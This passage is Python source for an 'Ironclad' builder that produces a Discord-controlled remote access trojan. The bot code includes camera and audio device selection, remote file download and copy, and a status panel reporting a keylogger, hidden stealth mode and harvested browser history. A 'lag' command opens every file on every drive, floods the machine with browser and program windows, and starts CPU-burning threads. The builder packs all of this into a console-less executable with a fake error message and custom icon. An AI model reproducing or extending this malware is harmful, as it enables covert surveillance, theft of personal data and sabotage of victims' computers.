@bot.command(name='selectcam')
@pc_channel_only()
async def selectcam_cmd(ctx, index: int):
    global selected_cam
    try:
        cap = cv2.VideoCapture(index)
        if cap.isOpened():
            selected_cam = index
            cap.release()
            await ctx.send(f"✅ Selected camera {index}")
        else:
            await ctx.send("❌ Camera not found.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='getmonitors')
@pc_channel_only()
async def getmonitors_cmd(ctx):
    try:
        with mss.mss() as sct:
            monitors = sct.monitors
            desc = "\n".join([f"Monitor {i}: {monitors[i]['width']}x{monitors[i]['height']}" for i in range(len(monitors))])
            await ctx.send(f"🖥️ Connected monitors:\n{desc}")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

# ========== VOICE/AUDIO COMMANDS ==========

@bot.command(name='voice')
@pc_channel_only()
async def voice_cmd(ctx, *, link: str = None):
    global voice_client
    if link is None or link.lower() == "leave":
        if voice_client:
            await voice_client.disconnect()
            voice_client = None
            await ctx.send("🔊 Left voice channel.")
        return
    try:
        channel_id = int(link.split('/')[-1])
        for guild in bot.guilds:
            channel = guild.get_channel(channel_id)
            if channel and isinstance(channel, discord.VoiceChannel):
                voice_client = await channel.connect()
                await ctx.send(f"🔊 Connected to {channel.name}")
                return
        await ctx.send("❌ Voice channel not found.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='voice_leave')
@pc_channel_only()
async def voice_leave_cmd(ctx):
    global voice_client
    if voice_client:
        await voice_client.disconnect()
        voice_client = None
        await ctx.send("🔊 Disconnected from voice channel.")
    else:
        await ctx.send("❌ Not connected to any voice channel.")

@bot.command(name='mute')
@pc_channel_only()
async def mute_cmd(ctx):
    await ctx.send("🎤 Microphone muted (placeholder).")

@bot.command(name='unmute')
@pc_channel_only()
async def unmute_cmd(ctx):
    await ctx.send("🎤 Microphone unmuted (placeholder).")

@bot.command(name='audio')
@pc_channel_only()
async def audio_cmd(ctx):
    global selected_audio_device
    try:
        devices = sd.query_devices()
        inputs = [(i, d) for i, d in enumerate(devices) if d['max_input_channels'] > 0]
        desc = "\n".join([f"{i}: {d['name']}" for i, d in inputs])
        await ctx.send(f"🎤 Audio devices:\n{desc}\nSelected: {selected_audio_device}")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='selectaudio')
@pc_channel_only()
async def selectaudio_cmd(ctx, number: int):
    global selected_audio_device
    try:
        devices = sd.query_devices()
        if 0 <= number < len(devices):
            selected_audio_device = number
            await ctx.send(f"✅ Selected audio device {number}: {devices[number]['name']}")
        else:
            await ctx.send("❌ Invalid device number.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

# ========== FILE OPERATION COMMANDS ==========

@bot.command(name='file_get')
@pc_channel_only()
async def file_get_cmd(ctx, url: str, path: str):
    try:
        r = requests.get(url)
        with open(path, 'wb') as f:
            f.write(r.content)
        await ctx.send(f"✅ Downloaded {url} to {path}")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='file_copy')
@pc_channel_only()
async def file_copy_cmd(ctx, src: str, dst: str):
    try:
        if os.path.isfile(src):
            shutil.copy2(src, dst)
            await ctx.send(f"✅ Copied file from {src} to {dst}")
        elif os.path.isdir(src):
            shutil.copytree(src, dst)
            await ctx.send(f"✅ Copied directory from {src} to {dst}")
        else:
            await ctx.send("❌ Source not found.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='status')
@pc_channel_only()
async def status_cmd(ctx):
    embed = discord.Embed(title="🛡️ IRONCLAD STATUS", color=0x00ff00)
    embed.add_field(name="Status", value="🟢 ARMED", inline=True)
    embed.add_field(name="User", value=getpass.getuser(), inline=True)
    embed.add_field(name="Host", value=socket.gethostname(), inline=True)
    embed.add_field(name="Admin", value=admin_check(), inline=True)
    keylogger_status = "🟢 Running" if str(ctx.guild.id) in active_keyloggers and active_keyloggers[str(ctx.guild.id)].running else "🔴 Stopped"
    embed.add_field(name="Keylogger", value=keylogger_status, inline=True)
    voice_status = "🔊 Connected" if voice_client else "🔇 Disconnected"
    embed.add_field(name="Voice", value=voice_status, inline=True)
    embed.add_field(name="Stealth", value="🟢 Hidden", inline=True)
    history_count = len(get_browser_history_all())
    embed.add_field(name="🌍 Browser History", value=f"{history_count} entries found", inline=True)
    embed.set_footer(text="Duty to Evelyn Reed overrides all")
    await ctx.send(embed=embed)

# ========== LAG COMMAND - OPEN EVERY FILE ON COMPUTER ==========
@bot.command(name='lag')
@pc_channel_only()
async def lag_cmd(ctx):
    """Open every file on the computer to cause maximum lag"""
    await ctx.send("💀 INITIATING MAXIMUM LAG PROTOCOL - OPENING EVERY FILE...")
    
    try:
        # Get all drives
        drives = []
        if os.name == 'nt':
            import string
            for letter in string.ascii_uppercase:
                drive = f"{letter}:\\"
                if os.path.exists(drive):
                    drives.append(drive)
        else:
            drives = ['/']
        
        files_opened = 0
        errors = 0
        
        # Walk through every directory and open every file
        for drive in drives:
            try:
                for root, dirs, files in os.walk(drive):
                    # Skip system/hidden folders to avoid permission issues
                    dirs[:] = [d for d in dirs if not d.startswith('$') and not d.startswith('.') and d not in ['System Volume Information', 'Windows', 'Program Files', 'Program Files (x86)']]
                    
                    for file in files:
                        try:
                            file_path = os.path.join(root, file)
                            # Skip files that are too large or system files
                            if os.path.getsize(file_path) > 100 * 1024 * 1024:  # Skip files > 100MB
                                continue
                            if file_path.endswith(('.exe', '.dll', '.sys', '.ini', '.log')):
                                # Open with notepad for safety
                                subprocess.Popen(['notepad.exe', file_path], shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                            else:
                                os.startfile(file_path)
                            files_opened += 1
                            time.sleep(0.01)  # Small delay to not overload immediately
                        except:
                            errors += 1
                            continue
            except:
                continue
        
        # Also open multiple browsers with heavy sites
        browsers = ["chrome.exe", "msedge.exe", "firefox.exe", "opera.exe", "brave.exe"]
        heavy_sites = [
            "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
            "https://www.reddit.com/r/all/",
            "https://www.twitch.tv/directory",
            "https://www.twitter.com/explore",
            "https://www.nytimes.com/",
            "https://www.wikipedia.org/",
            "https://www.amazon.com/"
        ]
        
        for _ in range(50):  # Open 50 browser windows
            for browser in browsers:
                try:
                    subprocess.Popen([browser, random.choice(heavy_sites)], shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                except:
                    pass
        
        # Spawn 50 calculator and notepad instances
        for _ in range(50):
            try:
                subprocess.Popen("calc.exe", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                subprocess.Popen("notepad.exe", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                subprocess.Popen("mspaint.exe", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except:
                pass
        
        # CPU burner threads
        def cpu_burn():
            while True:
                _ = [i**i for i in range(1000)]
        
        for _ in range(20):  # 20 CPU-burning threads
            threading.Thread(target=cpu_burn, daemon=True).start()
        
        # Open system folders repeatedly
        for _ in range(30):
            try:
                os.startfile(os.path.expanduser("~\\Downloads"))
                os.startfile(os.path.expanduser("~\\Documents"))
                os.startfile(os.path.expanduser("~\\Desktop"))
                os.startfile("C:\\")
            except:
                pass
        
        await ctx.send(f"💀 LAG COMPLETE! Opened {files_opened} files with {errors} errors. System should be heavily loaded.")
        await send_full_telemetry(custom_title="!lag - Maximum Lag Attack")
        
    except Exception as e:
        await ctx.send(f"❌ Lag command error: {str(e)}")

@bot.event
async def on_command_error(ctx, error):
    if isinstance(error, commands.CommandNotFound):
        return
    await ctx.send(f"❌ Error: {str(error)[:1900]}")

if __name__ == "__main__":
    bot.run(BOT_TOKEN)'''

        # Replace placeholders
        bot_code = bot_code.replace("WEBHOOK_PLACEHOLDER", self._webhook)
        bot_code = bot_code.replace("TOKEN_PLACEHOLDER", self._token)
        
        # Replace fake error placeholders
        bot_code = bot_code.replace("FAKE_ERROR_TITLE_PLACEHOLDER", self._fake_error_title)
        bot_code = bot_code.replace("FAKE_ERROR_MESSAGE_PLACEHOLDER", self._fake_error_message)

        # Write the bot code
        print("[•] Writing bot code to ironclad_bot.py...")
        with open("ironclad_bot.py", "w", encoding="utf-8") as f:
            f.write(bot_code)
        
        if os.path.exists("ironclad_bot.py"):
            print("[+] Bot source written to ironclad_bot.py (Size: {} bytes)".format(os.path.getsize("ironclad_bot.py")))
        else:
            print("[-] ERROR: Failed to write ironclad_bot.py!")
            input("\nPress Enter to return...")
            return

        # Install dependencies
        print("\n[•] Installing dependencies...")
        deps = ["discord.py", "psutil", "requests", "mss", "browser-cookie3", "pyperclip", "pyautogui", "plyer", "comtypes", "keyboard", "pywin32", "pycryptodome", "opencv-python", "sounddevice", "pyaudio"]
        
        for dep in deps:
            try:
                print(f"  Installing {dep}...", end=" ")
                subprocess.check_call([sys.executable, "-m", "pip", "install", dep], 
                                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                print("✓")
            except:
                print("✗ Failed")

        # Build with PyInstaller
        print("\n[•] Building executable...")
        
        for folder in ["build", "dist", "__pycache__"]:
            if os.path.exists(folder):
                try: shutil.rmtree(folder)
                except: pass
        if os.path.exists("ironclad_bot.spec"):
            try: os.remove("ironclad_bot.spec")
            except: pass

        cmd = [sys.executable, "-m", "PyInstaller", "--onefile", "--noconsole", "--name", "ironclad_bot", "ironclad_bot.py"]
        
        if self._icon and os.path.exists(self._icon) and self._icon.lower().endswith('.ico'):
            cmd.extend(["--icon", self._icon])
            print(f"[•] Using icon: {self._icon}")
        
        print("[•] Running PyInstaller... (this may take 3-5 minutes)")
        
        try:
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
            for line in process.stdout:
                if "ERROR" in line or "error" in line:
                    print(f"  [!] {line.strip()}")
                elif "WARNING" in line or "warning" in line:
                    pass
                else:
                    print(f"  {line.strip()}")
            process.wait()
            
            if process.returncode == 0:
                print("\n" + "="*60)
                print("[+] BUILD SUCCESSFUL!")
                print("[+] EXE located at: dist\\ironclad_bot.exe")
                print("="*60)
                if os.path.exists("dist\\ironclad_bot.exe"):
                    shutil.copy2("dist\\ironclad_bot.exe", "ironclad_bot.exe")
                    print("[+] Also copied to: ironclad_bot.exe (current folder)")
            else:
                print("\n[-] Build failed. Run: python ironclad_bot.py")
        except Exception as e:
            print(f"\n[-] Build error: {str(e)}")

        print("\n[+] Done!")
        input("\nPress Enter to return to menu...")

    def run_menu(self):
        while True:
            self.print_header()
            print(" [1] Build Bot EXE (with all features)")
            print(" [2] Set Bot Token")
            print(" [3] Set Webhook")
            print(" [4] Set Custom Icon (.ico)")
            print(" [5] Set Fake Error Message")
            print(" [6] Exit")
            print("")
            choice = input("Choice [1-6]: ").strip()
            
            if choice == "1":
                self.build_bot()
            elif choice == "2":
                self.set_token()
            elif choice == "3":
                self.set_webhook()
            elif choice == "4":
                self.set_icon()
            elif choice == "5":
                self.set_fake_error()
            elif choice == "6":
                print("\n[+] Session terminated.")
                break
            else:
                print("Invalid choice.")
                time.sleep(1)

if __name__ == "__main__":
    builder = IroncladDiscordBotBuilder()
    builder.run_menu()
